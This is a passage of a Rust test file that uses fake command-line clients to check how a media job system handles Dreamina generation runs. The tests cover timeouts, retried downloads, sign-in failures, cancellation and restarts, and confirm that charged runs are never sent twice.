            let cutout = read_submissions(&media)[&late].cutouts[0].submit_id.clone();
            inner.done.lock().unwrap().push(cutout);
        }
        assert_eq!(jobs.get(&next).unwrap()["status"], "running", "{case}");
        assert_eq!(once(&jobs, &late, |job| job["status"] == "done").await.get("warning").is_some(), refused, "{case}");
        assert_eq!(cli.sent.load(Ordering::SeqCst), 2, "{case}: no cutout is sent twice");
    }
}

/// Once Dreamina says after the timeout that it holds no record of the run, the job says that, its row back if it was swept,
/// and the run is no longer asked about in this session; queries that only went unanswered before did not end it.
#[tokio::test(start_paused = true)]
async fn a_timed_out_run_dreamina_turns_out_not_to_know_is_no_longer_asked_about() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let cli = Unfinished::new();
    let dreamina = stationary(cli.clone(), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let (wall, start) = (Marks::default().now, tokio::time::Instant::now());
    let began = wall();
    let clock = Marks { now: Arc::new(move || began + i64::try_from(start.elapsed().as_millis()).unwrap()), ..Marks::default() };
    let jobs = MediaJobs::new(Arc::new(MediaStore::with_marks(dir.path(), io, clock)), DreaminaTestGenerator::new(dreamina), Some(1));
    let id = jobs.start(&plain_picture()).await.unwrap()["id"].as_str().unwrap().to_owned();
    assert_eq!(ended(&jobs, &id).await["errorCode"], MEDIA_TIMEOUT);
    let submit = read_submissions(&dir.path().join("media"))[&id].submit_id.clone();

    cli.unanswered.store(true, Ordering::SeqCst);
    let before = cli.windows_of(&submit).len();
    tokio::time::sleep(Duration::from_secs(3600)).await;
    assert!(cli.windows_of(&submit).len() >= before + 5, "unanswered, it is asked about on");
    jobs.list();
    assert!(jobs.get(&id).is_none(), "the ended row left the table");

    cli.resubmittable.lock().unwrap().push(submit.clone());
    tokio::time::sleep(Duration::from_secs(11 * 60)).await;
    let left = jobs.get(&id).expect("the job says how it ended");
    assert_eq!((left["status"].as_str(), left["errorCode"].as_str()), (Some("failed"), Some(MEDIA_ALREADY_SUBMITTED)), "{left}");
    assert!(left["error"].as_str().unwrap().contains("could be submitted again"), "{left}");
    let asked = cli.windows_of(&submit).len();
    tokio::time::sleep(Duration::from_secs(3 * 3600)).await;
    assert_eq!(cli.windows_of(&submit).len(), asked, "it is no longer asked about");
    assert!(read_submissions(&dir.path().join("media")).contains_key(&id), "its record stays for the next start");
}

/// A late result whose download fails in passing is asked for on; one Dreamina refuses to hand over ends the job with that.
#[tokio::test(start_paused = true)]
async fn a_late_result_dreamina_refuses_to_hand_over_ends_its_collecting_and_a_passing_failure_does_not() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let cli = Unfinished::new();
    let dreamina = stationary(cli.clone(), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(dreamina), Some(1));
    let id = jobs.start(&plain_picture()).await.unwrap()["id"].as_str().unwrap().to_owned();
    ended(&jobs, &id).await;
    let submit = read_submissions(&dir.path().join("media"))[&id].submit_id.clone();
    *cli.failing_fetch.lock().unwrap() = Some(gateway_timeout());
    let before = cli.windows_of(&submit).len();
    cli.done.lock().unwrap().push(submit.clone());
    tokio::time::sleep(Duration::from_secs(2 * 3600)).await;
    assert!(cli.windows_of(&submit).len() >= before + 2, "it is asked about on");
    assert_eq!(jobs.get(&id).unwrap()["errorCode"], MEDIA_TIMEOUT);

    *cli.failing_fetch.lock().unwrap() = Some(failed_fetch(1, 1, "The request could not be completed.", "The download service returned HTTP status 403."));
    tokio::time::sleep(Duration::from_secs(3600)).await;
    let left = jobs.get(&id).unwrap();
    assert!(left["status"] == "failed" && left["error"].as_str().unwrap().contains("HTTP status 403"), "{left}");
    let asked = cli.windows_of(&submit).len();
    tokio::time::sleep(Duration::from_secs(3 * 3600)).await;
    assert_eq!(cli.windows_of(&submit).len(), asked, "it is no longer asked about");
    assert!(read_submissions(&dir.path().join("media")).contains_key(&id), "its record stays for the next start");
}

/// A timed-out cutout Dreamina wants a sign-in for says so on its job, and comes once the user has signed in.
#[tokio::test(start_paused = true)]
async fn a_late_cutout_that_needs_a_sign_in_says_so() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let media = dir.path().join("media");
    let cli = Unfinished::new();
    let dreamina = stationary(cli.clone(), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(dreamina), Some(1));
    let id = transparent_job(&jobs, 1).await;
    tokio::time::sleep(Duration::from_secs(60)).await;
    cli.done.lock().unwrap().push(read_submissions(&media)[&id].submit_id.clone());
    assert_eq!(ended(&jobs, &id).await["errorCode"], MEDIA_TIMEOUT);
    cli.signed_out.store(true, Ordering::SeqCst);
    tokio::time::sleep(Duration::from_secs(3600)).await;
    let waiting = jobs.get(&id).unwrap();
    assert_eq!((waiting["status"].as_str(), waiting["errorCode"].as_str()), (Some("failed"), Some("MEDIA_LANE_UNAUTHENTICATED")), "{waiting}");
    assert!(waiting["error"].as_str().unwrap().contains("sign in again"), "{waiting}");
    assert_eq!(runs_of(&cli.inner, &["resource", "download"]).len(), 1, "the picture is not fetched again each time");
    cli.signed_out.store(false, Ordering::SeqCst);
    let cutout = read_submissions(&media)[&id].cutouts[0].submit_id.clone();
    cli.done.lock().unwrap().push(cutout);
    once(&jobs, &id, |job| job["status"] == "done").await;
}

/// A batch of three on `cli` that ended done with the results of its last two sources, the first timed out: its store, its
/// jobs, its id and the first run's submission.
async fn batch_short_of_its_first(cli: &Arc<Unfinished>, dir: &Path) -> (Arc<MediaStore>, Arc<MediaJobs>, String, String) {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dreamina = stationary(cli.clone(), dir, io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let store = Arc::new(MediaStore::new(dir, io));
    let jobs = MediaJobs::new(store.clone(), Arc::new(BatchGenerator(DreaminaTestGenerator::new(dreamina))), Some(4));
    let video = json!({ "base64": "Y2xpcCBieXRlcw==", "mime": "video/mp4" });
    let started = jobs
        .start(&json!({ "lane": DREAMINA_LANE, "kind": "video", "model": EDIT_INTERPOLATE, "prompt": "smoother", "options": { "fps": 60 },
            "mediaReferences": [video.clone(), video.clone(), video] }))
        .await
        .unwrap();
    let id = started["id"].as_str().unwrap().to_owned();
    tokio::time::sleep(Duration::from_secs(60)).await;
    let items = read_submissions(&dir.join("media"))[&id].items.clone();
    cli.done.lock().unwrap().extend([items[1].submit_id.clone(), items[2].submit_id.clone()]);
    let partial = ended(&jobs, &id).await;
    assert_eq!((partial["status"].as_str(), partial["assetIds"].as_array().map(Vec::len)), (Some("done"), Some(2)), "{partial}");
    assert!(partial["warning"].as_str().unwrap().contains("timed out"), "{partial}");
    (store, jobs, id, items[0].submit_id.clone())
}

/// The warnings the saved results of the job carry in the gallery.
fn kept_warnings(store: &MediaStore, id: &str) -> Vec<String> {
    store.assets_of_job(id).unwrap().iter().filter_map(|asset| asset["warning"].as_str().map(str::to_owned)).collect()
}

/// A batch one of whose runs gives no result hands over the others at its limit, and the missing one joins them later,
/// after which neither the job nor any result says that something is still to collect.
#[tokio::test(start_paused = true)]
async fn a_batch_run_without_a_result_joins_the_others_once_it_answers() {
    let dir = tempfile::tempdir().unwrap();
    let cli = Unfinished::new();
    let (store, jobs, id, missing) = batch_short_of_its_first(&cli, dir.path()).await;
    assert_eq!(kept_warnings(&store, &id).len(), 1);
    cli.done.lock().unwrap().push(missing);
    let whole = once(&jobs, &id, |job| job["assetIds"].as_array().is_some_and(|assets| assets.len() == 3)).await;
    assert_eq!(whole["status"], "done", "{whole}");
    assert!(whole.get("warning").is_none(), "{whole}");
    assert_eq!(kept_warnings(&store, &id), Vec::<String>::new());
    assert!(read_submissions(&dir.path().join("media")).is_empty());
}

/// A batch that ended done stays done when its timed-out run makes nothing after all, whether it failed or Dreamina does
/// not know it: the job and its results say so instead of naming it as still being collected.
#[tokio::test(start_paused = true)]
async fn a_batch_that_ended_done_stays_done_when_its_timed_out_run_fails() {
    for known in [true, false] {
        let dir = tempfile::tempdir().unwrap();
        let cli = Unfinished::new();
        let (store, jobs, id, missing) = batch_short_of_its_first(&cli, dir.path()).await;
        let listed = if known { &cli.inner.failing } else { &cli.inner.unknown };
        listed.lock().unwrap().push("0".to_owned());
        cli.done.lock().unwrap().push(missing.clone());
        tokio::time::sleep(Duration::from_secs(11 * 60)).await;
        let settled = jobs.get(&id).unwrap();
        assert_eq!((settled["status"].as_str(), settled["assetIds"].as_array().map(Vec::len)), (Some("done"), Some(2)), "{settled}");
        assert!(settled["error"].is_null() && settled["errorCode"].is_null(), "{settled}");
        let said = settled["warning"].as_str().unwrap();
        assert!(said.contains(if known { "nothing came of source 1" } else { "on the next start: source 1" }), "{said}");
        assert!(!said.contains("timed out"), "{said}");
        assert_eq!(kept_warnings(&store, &id), [said]);
        let asked = cli.windows_of(&missing).len();
        tokio::time::sleep(Duration::from_secs(3 * 3600)).await;
        assert_eq!(cli.windows_of(&missing).len(), asked, "it is no longer asked about");
        assert_eq!(read_submissions(&dir.path().join("media")).contains_key(&id), !known);
    }
}

/// Charged runs collected after a restart are queried a few at a time and each at a low rate, never all together, and go
/// on being queried so once their jobs have timed out.
#[tokio::test(start_paused = true)]
async fn charged_runs_collected_after_a_restart_are_queried_a_few_at_a_time_at_a_low_rate() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let runs = left_charged(dir.path(), Duration::from_secs(60), 5).await;
    let cli = Unfinished::new();
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(stationary(cli.clone(), dir.path(), io)), Some(4));
    tokio::time::sleep(Duration::from_secs(6 * 3600)).await;
    for (job, submit) in &runs {
        let ended = jobs.get(job).unwrap();
        assert_eq!((ended["status"].as_str(), ended["errorCode"].as_str()), (Some("failed"), Some(MEDIA_TIMEOUT)), "{ended}");
        let windows = cli.windows_of(submit);
        // A query after pauses of 30 s doubling to ten minutes: six hours of them and the seven while the pauses grow.
        assert!((30..=44).contains(&windows.len()) && windows.iter().all(|window| window == "0"), "{job}: {windows:?}");
    }
    assert!(cli.most_at_once.load(Ordering::SeqCst) <= 2, "{} queries were under way at once", cli.most_at_once.load(Ordering::SeqCst));
}

/// A run is charged only to the account and space chosen when its job was submitted: once the choice changed, nothing is
/// placed or spent.
#[tokio::test]
async fn a_run_is_refused_once_the_payer_chosen_at_submission_is_no_longer_chosen() {
    let (_dir, cli, dreamina) = connected(6).await;
    let mut options = json!({ "aspectRatio": "1:1" });
    options[super::dreamina::PAYER_OPTION] = json!("another account\nanother-team");
    let refused = generate_image(&dreamina, options.clone()).await.unwrap_err();
    assert_eq!(refused.code.as_deref(), Some("MEDIA_PAYER_CHANGED"), "{}", refused.message);
    assert!(!cli.steps().iter().any(|step| step == "node create" || step == "node run"), "{:?}", cli.steps());
    options[super::dreamina::PAYER_OPTION] = json!(dreamina.payer().await);
    generate_image(&dreamina, options).await.unwrap();
}

/// A CLI whose fetches of a result answer `failure(n)` for the n-th of them (from 0) and go through where that is none. A
/// failed one leaves part of a file behind; one at `held` lasts until it is canceled. `started` is told of each.
struct FailingDownloads {
    inner: Arc<FakeCli>,
    failure: Box<dyn Fn(usize) -> Option<CliReply> + Send + Sync>,
    held: Option<usize>,
    fetches: AtomicUsize,
    used_folder: AtomicBool,
    /// A fetch found the folder of one before it still there.
    left_folder: AtomicBool,
    started: watch::Sender<usize>,
}

impl FailingDownloads {
    fn new(failure: impl Fn(usize) -> Option<CliReply> + Send + Sync + 'static, held: Option<usize>) -> Arc<Self> {
        Arc::new(Self {
            inner: FakeCli::new(6),
            failure: Box::new(failure),
            held,
            fetches: AtomicUsize::new(0),
            used_folder: AtomicBool::new(false),
            left_folder: AtomicBool::new(false),
            started: watch::channel(0).0,
        })
    }

    fn fetched(&self) -> usize {
        self.fetches.load(Ordering::SeqCst)
    }
}

#[async_trait]
impl DreaminaCli for FailingDownloads {
    async fn installed(&self) -> bool {
        true
    }

    async fn install(&self, terminal: &str, command: &str) -> Result<(), String> {
        self.inner.install(terminal, command).await
    }

    async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
        if !args.starts_with(&["resource".to_owned(), "download".to_owned()]) {
            return self.inner.run(args, timeout, cancel).await;
        }
        let fetch = self.fetches.fetch_add(1, Ordering::SeqCst);
        self.started.send_replace(fetch + 1);
        let folder = PathBuf::from(value_of(&args, "--output"));
        if std::fs::read_dir(&folder).is_ok_and(|mut entries| entries.next().is_some()) {
            self.used_folder.store(true, Ordering::SeqCst);
        }
        if std::fs::read_dir(folder.parent().unwrap()).unwrap().count() > 1 {
            self.left_folder.store(true, Ordering::SeqCst);
        }
        if self.held == Some(fetch) {
            match cancel {
                Some(cancel) => cancel.cancelled().await,
                None => std::future::pending().await,
            }
            return CliReply { exit: -1, timed_out: false, body: Value::Null, output: String::new() };
        }
        let Some(failed) = (self.failure)(fetch) else { return self.inner.run(args, timeout, cancel).await };
        std::fs::create_dir_all(&folder).unwrap();
        std::fs::write(folder.join("result.png"), b"part of a fi").unwrap();
        failed
    }
}

fn failed_fetch(exit: i32, code: i64, message: &str, cause: &str) -> CliReply {
    let body = json!({ "schemaVersion": "2", "ok": false, "error": { "code": code, "message": message, "diagnostics": [{ "detail": cause }] } });
    CliReply { exit, timed_out: false, body, output: String::new() }
}

/// What Dreamina answered for finished 4K pictures that it handed over later.
fn gateway_timeout() -> CliReply {
    failed_fetch(1, 1, "The request could not be completed.", "The download service returned HTTP status 504.")
}

fn plain_picture() -> Value {
    json!({ "lane": DREAMINA_LANE, "kind": "image", "model": "seedream_4.5", "prompt": "a paper boat", "options": { "aspectRatio": "1:1", "resolution": "2K" } })
}

/// A charged picture whose fetch fails in passing is fetched again within its job, which ends as any other; the run is
/// sent once and nothing a failed fetch left is read.
#[tokio::test(start_paused = true)]
async fn a_result_whose_fetch_fails_in_passing_is_fetched_again_within_its_job() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let cli = FailingDownloads::new(
        |fetch| match fetch {
            0 => Some(gateway_timeout()),
            1 => Some(CliReply { exit: -1, timed_out: true, body: Value::Null, output: String::new() }),
            2 => Some(failed_fetch(1, 1, "The request could not be completed.", "The network connection was reset.")),
            _ => None,
        },
        None,
    );
    let dreamina = stationary(cli.clone(), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let store = Arc::new(MediaStore::new(dir.path(), io));
    let jobs = MediaJobs::new(store.clone(), DreaminaTestGenerator::new(dreamina), Some(4));
    let id = jobs.start(&plain_picture()).await.unwrap()["id"].as_str().unwrap().to_owned();
    let done = ended(&jobs, &id).await;
    assert_eq!(done["status"], "done", "{done}");
    assert_eq!(cli.fetched(), 4);
    assert_eq!(runs_of(&cli.inner, &["node", "run"]).len(), 1, "the run is sent once");
    let (_, saved) = store.read_original(done["assetId"].as_str().unwrap(), 1024).unwrap().unwrap();
    assert_eq!(saved, [cli.inner.result.as_slice(), b"resource-1"].concat());
    assert!(!cli.used_folder.load(Ordering::SeqCst), "each fetch has an empty folder");
    assert!(!cli.left_folder.load(Ordering::SeqCst), "what a failed fetch left is removed before the next");
    assert!(!read_submissions(&dir.path().join("media")).contains_key(&id), "its records go once the result is saved");
}

/// A fetch that keeps failing in passing is given up half an hour after it first failed, with the reason and where the
/// result is; the run's record and node stay, so the next start collects it.
#[tokio::test(start_paused = true)]
async fn a_result_that_still_cannot_be_fetched_half_an_hour_later_is_left_for_the_next_start() {
    let dir = tempfile::tempdir().unwrap();
    let cli = FailingDownloads::new(|_| Some(gateway_timeout()), None);
    let dreamina = stationary(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let began = tokio::time::Instant::now();
    let mut options = json!({ "aspectRatio": "1:1", "resolution": "2K" });
    options[JOB_ID_OPTION] = json!("job-504");
    let failure = generate_image(&dreamina, options).await.unwrap_err();
    assert_eq!(began.elapsed(), Duration::from_secs(30 * 60));
    assert_eq!(cli.fetched(), 8, "at once, after pauses of 30 s doubling to ten minutes, and at the end");
    assert_eq!(failure.code.as_deref(), Some("MEDIA_UPSTREAM_FAILED"));
    assert!(
        failure
            .message
            .starts_with("Dreamina could not download the result: The request could not be completed. The download service returned HTTP status 504")
    );
    assert!(failure.message.contains("The result is kept on your Dreamina canvas"), "{}", failure.message);
    assert_eq!(runs_of(&cli.inner, &["node", "run"]).len(), 1);
    assert!(deleted_nodes(&cli.inner).is_empty(), "its node stays on the canvas");
    assert!(dreamina.pending_submissions().await.contains_key("job-504"), "its record stays");
}

/// A failure that fetching again cannot change ends the job at once.
#[tokio::test(start_paused = true)]
async fn a_fetch_that_fails_for_good_is_not_repeated() {
    let failures = [
        (FakeCli::login_required(), "MEDIA_LANE_UNAUTHENTICATED"),
        (failed_fetch(1, 20009, "The canvas is unavailable.", ""), "MEDIA_UPSTREAM_FAILED"),
        (failed_fetch(1, 6, "The resource is unavailable.", ""), "MEDIA_UPSTREAM_FAILED"),
        (failed_fetch(1, 1, "The download did not complete.", "The local disk has no space available."), "MEDIA_UPSTREAM_FAILED"),
        (failed_fetch(1, 1, "The request could not be completed.", "The download service returned HTTP status 403."), "MEDIA_UPSTREAM_FAILED"),
    ];
    for (reply, code) in failures {
        let said = reply.error_text();
        let dir = tempfile::tempdir().unwrap();
        let cli = FailingDownloads::new(move |_| Some(reply.clone()), None);
        let dreamina = stationary(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
        dreamina.set(&json!({ "connected": true })).await.unwrap();
        let began = tokio::time::Instant::now();
        let failure = generate_image(&dreamina, json!({ "aspectRatio": "1:1", "resolution": "2K" })).await.unwrap_err();
        assert_eq!((cli.fetched(), began.elapsed()), (1, Duration::ZERO), "{said}");
        assert_eq!(failure.code.as_deref(), Some(code), "{said}");
    }
}

/// Canceling a job that waits to fetch its result again, or fetches it again, ends it promptly as charged, with its
/// record kept for the next start.
#[tokio::test(start_paused = true)]
async fn canceling_ends_the_wait_for_another_fetch_and_that_fetch() {
    let io = mixdog_rt::testing::tokens().durability_io;
    for (held, fetches) in [(None, 1), (Some(1), 2)] {
        let dir = tempfile::tempdir().unwrap();
        let cli = FailingDownloads::new(|_| Some(gateway_timeout()), held);
        let dreamina = stationary(cli.clone(), dir.path(), io);
        dreamina.set(&json!({ "connected": true })).await.unwrap();
        let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(dreamina), Some(4));
        let id = jobs.start(&plain_picture()).await.unwrap()["id"].as_str().unwrap().to_owned();
        cli.started.subscribe().wait_for(|started| *started == fetches).await.unwrap();
        let canceled_at = tokio::time::Instant::now();
        assert_eq!(jobs.cancel(&id).await["alreadySubmitted"], true);
        let canceled = ended(&jobs, &id).await;
        assert!(canceled_at.elapsed() < Duration::from_secs(5), "{:?}", canceled_at.elapsed());
        assert_eq!(canceled["errorCode"], MEDIA_ALREADY_SUBMITTED, "{canceled}");
        assert!(canceled["error"].as_str().unwrap().contains("project-1"), "{canceled}");
        assert_eq!(cli.fetched(), fetches);
        assert!(read_submissions(&dir.path().join("media")).contains_key(&id), "its record stays");
    }
}

/// Canceling a batch that waits to fetch a result again, or fetches it again, ends it as charged with every run still to
/// collect: with an earlier result in hand, with none, and with another run open, which is not asked about any more.
#[tokio::test(start_paused = true)]
async fn canceling_a_batch_while_it_fetches_again_leaves_every_run_to_collect() {
    for held in [false, true] {
        for (case, failing, fails_from, waits) in [("one in hand", None, 1, 2), ("none", Some("0"), 0, 2), ("another open", None, 0, 1)] {
            let dir = tempfile::tempdir().unwrap();
            let cli = FailingDownloads::new(move |fetch| (fetch >= fails_from).then(gateway_timeout), held.then_some(fails_from + 1));
            cli.inner.failing.lock().unwrap().extend(failing.map(str::to_owned));
            let dreamina = stationary(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
            dreamina.set(&json!({ "connected": true })).await.unwrap();
            let mut options = json!({ "resolution": "4K" });
            options[JOB_ID_OPTION] = json!("job-batch");
            let cancel = CancellationToken::new();
            let request = DreaminaRequest {
                kind: "image",
                model: EDIT_UPSCALE,
                prompt: "",
                options: &options,
                references: vec![finished_image().await, finished_image().await],
                clips: Vec::new(),
                cancel: &cancel,
                progress: &|_| {},
            };
            let fetches = fails_from + if held { 2 } else { 1 };
            let stop = async {
                cli.started.subscribe().wait_for(|started| *started == fetches).await.unwrap();
                cancel.cancel();
            };
            let (ended, ()) = tokio::join!(dreamina.generate(request), stop);
            let failure = ended.err().unwrap_or_else(|| panic!("{case}: a canceled batch is not done"));
            assert_eq!(failure.code.as_deref(), Some(MEDIA_ALREADY_SUBMITTED), "{case}");
            assert!(failure.message.starts_with("Dreamina already started and charged"), "{case}: {}", failure.message);
            assert_eq!((cli.fetched(), runs_of(&cli.inner, &["operation", "wait"]).len()), (fetches, waits), "{case}");
            let journaled = dreamina.pending_submissions().await.remove("job-batch").expect("its record stays");
            assert!(journaled.items.iter().all(|item| !item.collected), "{case}: {journaled:?}");
        }
    }
}

/// A CLI that answers every `step` submission with `ok: false` and exit 1, and holds no record of those runs.
struct UnclearSubmission {
    inner: Arc<FakeCli>,
    step: &'static str,
}

#[async_trait]
impl DreaminaCli for UnclearSubmission {
    async fn installed(&self) -> bool {
        true
    }

    async fn install(&self, terminal: &str, command: &str) -> Result<(), String> {
        self.inner.install(terminal, command).await
    }

    async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
        if args.starts_with(&["node".to_owned(), self.step.to_owned()]) {
            self.inner.calls.lock().unwrap().push(args);
            return failed_fetch(1, 1, "The request could not be completed.", "There are too many generation requests.");
        }
        if args.starts_with(&["operation".to_owned(), "wait".to_owned()])
            && runs_of(&self.inner, &["node", self.step]).iter().any(|call| values_of(call, "--submit-id").contains(&args[2]))
        {
            return ok(json!({ "state": "unknown", "resources": [], "submission": { "state": "absent", "resubmittable": true } }));
        }
        self.inner.run(args, timeout, cancel).await
    }
}

/// A submission answered with an error that leaves open whether it runs is followed and never sent again; when Dreamina
/// turns out not to know the run, the user reads that error, after a restart too.
#[tokio::test(start_paused = true)]
async fn an_unclear_answer_to_a_submission_is_told_when_dreamina_does_not_know_the_run() {
    const SAID: &str = "There are too many generation requests";
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let cli = Arc::new(UnclearSubmission { inner: FakeCli::new(6), step: "run" });
    let dreamina = stationary(cli.clone(), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let start = |dreamina| MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(dreamina), Some(4));
    let jobs = start(dreamina);
    let id = jobs.start(&plain_picture()).await.unwrap()["id"].as_str().unwrap().to_owned();
    let first = ended(&jobs, &id).await;
    let next = ended(&start(stationary(cli.clone(), dir.path(), io)), &id).await;
    for told in [first, next] {
        assert_eq!((told["status"].as_str(), told["errorCode"].as_str()), (Some("failed"), Some(MEDIA_ALREADY_SUBMITTED)), "{told}");
        let error = told["error"].as_str().unwrap();
        assert!(error.contains(SAID) && error.contains("Mixdog does not send it again") && error.contains("project-1"), "{error}");
    }
    assert_eq!(runs_of(&cli.inner, &["node", "run"]).len(), 1, "it is sent once");

    for sources in [1, 2] {
        let dir = tempfile::tempdir().unwrap();
        let cli = Arc::new(UnclearSubmission { inner: FakeCli::new(6), step: "upscale" });
        let dreamina = stationary(cli.clone(), dir.path(), io);
        dreamina.set(&json!({ "connected": true })).await.unwrap();
        let mut pictures = Vec::new();
        for _ in 0..sources {
            pictures.push(finished_image().await);
        }
        let failure = generate(&dreamina, ("image", EDIT_UPSCALE), json!({ "resolution": "4K" }), pictures, &[]).await.unwrap_err();
        assert_eq!(failure.code.as_deref(), Some(MEDIA_ALREADY_SUBMITTED), "{sources}");
        assert!(failure.message.contains(SAID), "{sources}: {}", failure.message);
        assert_eq!(runs_of(&cli.inner, &["node", "upscale"]).len(), 1, "{sources}");
    }

    let dir = tempfile::tempdir().unwrap();
    let cli = Arc::new(UnclearSubmission { inner: FakeCli::new(6), step: "cutout" });
    let dreamina = stationary(cli.clone(), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let kept = generate_image(&dreamina, json!({ "aspectRatio": "1:1", "resolution": "2K", "background": "transparent" })).await.unwrap();
    let warning = kept.warning.unwrap();
    assert!(warning.contains("no record of its removal") && warning.contains(SAID), "{warning}");
    assert_eq!(runs_of(&cli.inner, &["node", "cutout"]).len(), 1);
}

/// A charged run collected after a restart has its result fetched again too, without being sent again.
#[tokio::test(start_paused = true)]
async fn a_run_collected_after_a_restart_has_its_result_fetched_again() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let (job, _) = left_charged(dir.path(), Duration::from_secs(60), 1).await.remove(0);
    let cli = FailingDownloads::new(|fetch| (fetch == 0).then(gateway_timeout), None);
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(stationary(cli.clone(), dir.path(), io)), Some(4));
    let done = ended(&jobs, &job).await;
    assert_eq!(done["status"], "done", "{done}");
    assert_eq!(cli.fetched(), 2);
    assert!(runs_of(&cli.inner, &["node", "run"]).is_empty(), "nothing is sent again");
}

/// The results of a batch are fetched again too; when none can be, the batch waits half an hour once, not for each.
#[tokio::test(start_paused = true)]
async fn a_batch_fetches_its_results_again_within_one_shared_wait() {
    for lasting in [false, true] {
        let dir = tempfile::tempdir().unwrap();
        let cli = FailingDownloads::new(move |fetch| (lasting || fetch == 1).then(gateway_timeout), None);
        let dreamina = stationary(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
        dreamina.set(&json!({ "connected": true })).await.unwrap();
        let pictures = vec![finished_image().await, finished_image().await, finished_image().await];
        let mut options = json!({ "resolution": "4K" });
        options[JOB_ID_OPTION] = json!("job-batch");
        let began = tokio::time::Instant::now();
        let media = generate(&dreamina, ("image", EDIT_UPSCALE), options, pictures, &[]).await;
        if lasting {
            let failure = media.unwrap_err();
            assert!(failure.message.contains("HTTP status 504"), "{}", failure.message);
            assert_eq!((began.elapsed(), cli.fetched()), (Duration::from_secs(30 * 60), 10));
            assert!(dreamina.pending_submissions().await.contains_key("job-batch"));
        } else {
            let made: Vec<String> = imported_nodes(&cli.inner).iter().map(|node| format!("made-{node}")).collect();
            assert_eq!(made_from(&cli.inner, &media.unwrap()), made);
            assert_eq!(cli.fetched(), 4);
        }
        assert_eq!(runs_of(&cli.inner, &["node", "upscale"]).len(), 1, "the batch is sent once");
    }
}
